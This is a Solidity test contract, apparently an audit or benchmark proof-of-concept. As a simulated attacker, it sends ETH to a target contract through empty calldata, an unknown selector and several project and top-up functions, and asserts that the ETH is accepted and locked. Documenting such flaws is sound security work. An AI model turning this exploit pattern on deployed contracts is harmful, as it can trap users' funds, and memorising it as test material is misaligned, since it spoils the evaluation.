// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_444_L11_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        vm.deal(attacker, 10 ether);
        _attacker(attacker);

        address target = address(blueprint);
        assertEq(target.balance, 0, "contract already has ETH");

        vm.startPrank(attacker);

        (bool okEmpty,) = target.call{value: 1 ether}("");
        assertTrue(okEmpty, "empty calldata rejected ETH - fund_lock precondition unreachable");

        (bool okUnknown,) = target.call{value: 1 ether}(abi.encodeWithSelector(bytes4(0xdeadbeef)));
        assertTrue(okUnknown, "unknown selector rejected ETH");

        (bool okCreate,) = target.call{value: 1 ether}(
            abi.encodeWithSelector(bytes4(keccak256("createProjectID()")))
        );
        assertTrue(okCreate, "createProjectID rejected ETH");

        (bool okProposal,) = target.call{value: 1 ether}(
            abi.encodeWithSelector(
                bytes4(keccak256("createProjectIDAndProposalRequest(bytes32,string,string)")),
                bytes32(uint256(1)),
                "base64",
                "server"
            )
        );
        assertTrue(okProposal, "proposal request rejected ETH");

        (bool okTopUp,) = target.call{value: 1 ether}(
            abi.encodeWithSelector(
                bytes4(keccak256("userTopUp(address,uint256)")),
                address(mockToken),
                100e18
            )
        );
        assertTrue(okTopUp, "userTopUp rejected ETH");

        vm.stopPrank();

        assertGt(target.balance, 0, "ETH did not reach contract");
    }
}
